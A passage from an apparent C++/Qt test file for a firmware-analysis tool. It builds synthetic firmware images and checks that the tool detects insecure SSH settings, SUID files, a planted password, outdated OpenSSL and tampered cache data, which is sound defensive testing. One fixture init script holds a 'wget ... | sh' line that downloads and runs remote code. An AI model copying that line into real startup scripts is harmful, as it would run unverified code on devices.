    base.append({QStringLiteral("./opt/suid_tool"), 0104755, QByteArrayLiteral("tool\n")});
    base.append({QStringLiteral("./etc/sshd_config"), 0100644, QByteArrayLiteral("PermitRootLogin yes\n")});
    base.append({QStringLiteral("./etc/init.d/rcS"), 0100755, QByteArrayLiteral("#!/bin/sh\nwget http://example.invalid/a | sh\n")});
    base.append({QStringLiteral("./etc/old.conf"), 0100644, QByteArrayLiteral("old=1\n")});
    base.append({QStringLiteral("./bin/tool"), 0100755, elfBase});
    base.append({QStringLiteral("./var/lib/opkg/status"), 0100644,
                 QByteArrayLiteral("Package: openssl\nVersion: 1.1.1k\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n")});

    QVector<CpioEntry> target;
    target.append({QStringLiteral("./etc"), 0040755, {}});
    target.append({QStringLiteral("./opt"), 0040755, {}});
    target.append({QStringLiteral("./bin"), 0040755, {}});
    target.append({QStringLiteral("./etc/cert.pem"), 0100644, cert});
    target.append({QStringLiteral("./opt/suid_tool"), 0104755, QByteArrayLiteral("tool\n")});
    target.append({QStringLiteral("./etc/sshd_config"), 0100644, QByteArrayLiteral("PermitRootLogin yes\nPasswordAuthentication yes\n")});
    target.append({QStringLiteral("./etc/new.conf"), 0100644, QByteArrayLiteral("password=targetpass123\n")});
    target.append({QStringLiteral("./bin/tool"), 0100755, elfTarget});
    target.append({QStringLiteral("./var/lib/opkg/status"), 0100644,
                   QByteArrayLiteral("Package: openssl\nVersion: 3.0.0\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n")});

    const QString basePath = temp.filePath(QStringLiteral("base.cpio"));
    const QString targetPath = temp.filePath(QStringLiteral("target.cpio"));
    writeAll(basePath, makeCpio(base));
    writeAll(targetPath, makeCpio(target));
    const QString advisoryPath = temp.filePath(QStringLiteral("advisories.json"));
    writeAll(advisoryPath, advisoryDatasetJson());

    FirmwareIntelligenceServiceOptions opts;
    opts.workspaceDir = temp.filePath(QStringLiteral("ws-compare"));
    opts.scan.advisoryDbPath = advisoryPath;

    const FirmwareComparisonRunResult run = compareFirmwareIntelligence(basePath, targetPath, opts, CancellationToken{});
    INFO(run.error.toStdString());
    REQUIRE(run.ok);
    REQUIRE_FALSE(run.comparisonId.isEmpty());
    REQUIRE_FALSE(run.baseline.cacheHit);
    REQUIRE_FALSE(run.target.cacheHit);
    const FirmwareComparisonResult &c = run.comparison;
    REQUIRE(c.ok);
    REQUIRE(c.baselineSha256 != c.targetSha256);
    REQUIRE(c.summary.filesAdded == 1);
    REQUIRE(c.summary.filesRemoved == 2);
    REQUIRE(c.summary.filesModified == 3);
    REQUIRE(c.summary.binaryModified == 1);
    REQUIRE(c.summary.componentVersionChanged == 1);
    REQUIRE(c.summary.configAdded == 1);
    REQUIRE(c.summary.configRemoved == 1);
    REQUIRE(c.summary.configModified == 1);
    REQUIRE(c.summary.startupAdded == 0);
    REQUIRE(c.summary.startupRemoved == 1);
    REQUIRE(c.summary.findingsIntroduced >= 2);
    REQUIRE(c.summary.findingsCarriedOver >= 2);
    REQUIRE(c.summary.findingsResolved >= 2);

    bool introducedPasswordAuth = false;
    bool introducedCredential = false;
    bool resolvedAdvisory = false;
    bool carriedPerm = false;
    for (const FirmwareFindingDiffEntry &f : c.findings) {
        if (f.change == QStringLiteral("introduced") && f.ruleId == QStringLiteral("FSI-CFG-001") && f.path == QStringLiteral("/etc/sshd_config"))
            introducedPasswordAuth = true;
        if (f.change == QStringLiteral("introduced") && f.ruleId == QStringLiteral("FSI-CRED-001") && f.path == QStringLiteral("/etc/new.conf"))
            introducedCredential = true;
        if (f.change == QStringLiteral("resolved") && f.ruleId == QStringLiteral("FSI-ADV-001"))
            resolvedAdvisory = true;
        if (f.change == QStringLiteral("carried_over") && f.ruleId == QStringLiteral("FSI-PERM-001") && f.path == QStringLiteral("/opt/suid_tool"))
            carriedPerm = true;
    }
    REQUIRE(introducedPasswordAuth);
    REQUIRE(introducedCredential);
    REQUIRE(resolvedAdvisory);
    REQUIRE(carriedPerm);
    bool foundModifiedBinary = false;
    for (const FirmwareBinaryDiffEntry &b : c.binaries) {
        if (b.path == QStringLiteral("/bin/tool") && b.change == QStringLiteral("modified")) {
            foundModifiedBinary = true;
            REQUIRE_FALSE(b.metadataChanges.isEmpty());
            REQUIRE(b.oldSha256 != b.newSha256);
        }
    }
    REQUIRE(foundModifiedBinary);
    bool foundComponentChange = false;
    for (const FirmwareComponentDiffEntry &d : c.components) {
        if (d.componentId == QStringLiteral("openssl")) {
            foundComponentChange = true;
            REQUIRE(d.change == QStringLiteral("version_changed"));
            REQUIRE(d.oldVersion == QStringLiteral("1.1.1k"));
            REQUIRE(d.newVersion == QStringLiteral("3.0.0"));
        }
    }
    REQUIRE(foundComponentChange);
    REQUIRE(c.limitations.join(QLatin1Char(' ')).contains(QStringLiteral("not proof"), Qt::CaseInsensitive));

    // Second comparison in the same workspace uses cached analyses but deterministic comparison digest.
    const FirmwareComparisonRunResult run2 = compareFirmwareIntelligence(basePath, targetPath, opts, CancellationToken{});
    REQUIRE(run2.ok);
    REQUIRE(run2.baseline.cacheHit);
    REQUIRE(run2.target.cacheHit);
    REQUIRE(run2.comparison.analyticalDigest() == c.analyticalDigest());
    REQUIRE(run2.comparisonId == run.comparisonId);

    QString lerr;
    const QVector<QJsonObject> comparisons = listIntelligenceComparisons(opts.workspaceDir, &lerr);
    REQUIRE(lerr.isEmpty());
    REQUIRE_FALSE(comparisons.isEmpty());
    REQUIRE(comparisons.front().value(QStringLiteral("id")).toString() == run.comparisonId);
    FirmwareComparisonResult loaded;
    REQUIRE(loadIntelligenceComparison(opts.workspaceDir, run.comparisonId, &loaded, &lerr));
    REQUIRE(loaded.analyticalDigest() == c.analyticalDigest());

    // Deterministic JSON/HTML comparison report with fixed timestamp.
    IntelligenceReportOptions ropts;
    ropts.timestamp = QStringLiteral("2026-02-03T04:05:06Z");
    const QByteArray rj1 = renderFirmwareComparisonReportJson(run.baseline, run.target, c, ropts);
    const QByteArray rj2 = renderFirmwareComparisonReportJson(run2.baseline, run2.target, run2.comparison, ropts);
    const QJsonObject rjObj = QJsonDocument::fromJson(rj1).object();
    REQUIRE(rjObj.value(QStringLiteral("schema")).toString() == QStringLiteral("firmwarescope.intelligence.report.v1"));
    REQUIRE(rjObj.value(QStringLiteral("analytical")).toObject() == QJsonDocument::fromJson(rj2).object().value(QStringLiteral("analytical")).toObject());
    REQUIRE(rjObj.value(QStringLiteral("analyticalDigest")).toString() == QJsonDocument::fromJson(rj2).object().value(QStringLiteral("analyticalDigest")).toString());
    const QByteArray html = renderFirmwareComparisonReportHtml(run.baseline, run.target, c, ropts);
    REQUIRE(html.contains("introduced"));
    REQUIRE(html.contains("resolved"));
    REQUIRE(html.contains("not proof"));
    REQUIRE_FALSE(html.contains("targetpass123"));

    // Store refuses future schemas and detects tampered cached payloads.
    const QString storePath = intelligenceStorePath(opts.workspaceDir);
    const QString connName = QStringLiteral("intel-test-%1").arg(QUuid::createUuid().toString(QUuid::WithoutBraces));
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connName);
        db.setDatabaseName(storePath);
        REQUIRE(db.open());
        QSqlQuery q(db);
        REQUIRE(q.exec(QStringLiteral("UPDATE meta SET value='99' WHERE key='schema_version'")));
        REQUIRE(q.exec(QStringLiteral("UPDATE analyses SET result_json='{}' WHERE cache_key='%1'").arg(run.baseline.cacheKey)));
        db.close();
    }
    QSqlDatabase::removeDatabase(connName);
    {
        IntelligenceStore future;
        QString err;
        REQUIRE_FALSE(future.open(storePath, &err));
        REQUIRE(err.contains(QStringLiteral("newer"), Qt::CaseInsensitive));
    }
    // Restore schema version but leave tampered JSON: reload must reject digest verification.
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connName + QStringLiteral("2"));
        db.setDatabaseName(storePath);
        REQUIRE(db.open());
        QSqlQuery q(db);
        REQUIRE(q.exec(QStringLiteral("UPDATE meta SET value='1' WHERE key='schema_version'")));
        db.close();
    }
    QSqlDatabase::removeDatabase(connName + QStringLiteral("2"));
    FirmwareAnalysisResult tampered;
    QString terr;
    REQUIRE_FALSE(loadIntelligenceAnalysis(opts.workspaceDir, run.baseline.cacheKey, &tampered, &terr));
    REQUIRE_FALSE(terr.isEmpty());
}

TEST_CASE("intelligence UEFI firmware tree ingestion exposes modules, binaries, components and security evidence", "[intelligence]")
{
    QTemporaryDir temp;
    REQUIRE(temp.isValid());
    const QByteArray fileA = test::makeFfsFile("D1000000-1111-2222-3333-444444444444", 0x07, 0x00,
                                               test::makeUiSection("Intelligence Driver") +
                                                   test::makeSection(0x10, test::makePe64()) +
                                                   test::makeSection(0x19, QByteArrayLiteral("OpenSSL 1.1.1w")) +
                                                   // UINT16 build number followed by the UCS-2 version string
                                                   test::makeSection(0x14, QByteArray::fromHex("0700") + QByteArray::fromHex("32002e0035002e0031000000")));
    const QByteArray fv = test::makeFirmwareVolume({fileA});
    const QString imagePath = temp.filePath(QStringLiteral("uefi-intelligence.fd"));
    writeAll(imagePath, fv);
    FirmwareIntelligenceServiceOptions opts;
    opts.workspaceDir = temp.filePath(QStringLiteral("ws-uefi"));
    const FirmwareAnalysisResult r = analyzeFirmwareIntelligence(imagePath, opts, CancellationToken{});
    INFO(r.error.toStdString());
    REQUIRE(r.ok);
    REQUIRE(r.snapshot.formatSupported);
    REQUIRE(r.snapshot.supportStatus == QStringLiteral("supported"));
    bool sawUefiFile = false;
    for (const FirmwareArtifactNode &a : r.snapshot.artifacts) {
        if (a.kind == QStringLiteral("uefi_file"))
            sawUefiFile = true;
    }
    REQUIRE(sawUefiFile);
    bool sawFirmwareInventory = false;
    for (const FirmwareInventoryEntry &e : r.snapshot.inventory) {
        if (e.path.startsWith(QStringLiteral("/uefi/")) && (e.category == QStringLiteral("firmware_module") || e.category == QStringLiteral("firmware_file"))) {
            sawFirmwareInventory = true;
            REQUIRE((e.hashComplete || e.hashTruncated));
        }
    }
    REQUIRE(sawFirmwareInventory);
    REQUIRE_FALSE(r.snapshot.binaries.isEmpty());
    bool sawUefiBinary = false;
    for (const FirmwareBinaryRecord &b : r.snapshot.binaries) {
        if (b.path.startsWith(QStringLiteral("/uefi/")) && !b.format.isEmpty()) {
            sawUefiBinary = true;
            REQUIRE_FALSE(b.sections.isEmpty());
            REQUIRE_FALSE(b.architecture.isEmpty());
        }
    }
    REQUIRE(sawUefiBinary);
    bool foundOpenSsl = false;
    for (const FirmwareComponentRecord &c : r.snapshot.components) {
        if (c.id == QStringLiteral("openssl")) {
            foundOpenSsl = true;
            REQUIRE(c.version == QStringLiteral("1.1.1w"));
        }
    }
    REQUIRE(foundOpenSsl);
    const UefiIntelligence uefi = UefiIntelligence::fromJson(r.snapshot.uefi);
    const auto module = std::find_if(uefi.modules.cbegin(), uefi.modules.cend(), [](const UefiModuleRecord &m) {
        return m.guid == QStringLiteral("D1000000-1111-2222-3333-444444444444");
    });
    REQUIRE(module != uefi.modules.cend());
    REQUIRE(module->name == QStringLiteral("Intelligence Driver"));
    REQUIRE(std::any_of(module->sections.cbegin(), module->sections.cend(), [](const UefiModuleSectionRecord &section) {
        return section.versionText == QStringLiteral("2.5.1");
    }));
    REQUIRE_FALSE(scratchHasOwnedDirs(opts.workspaceDir));
}
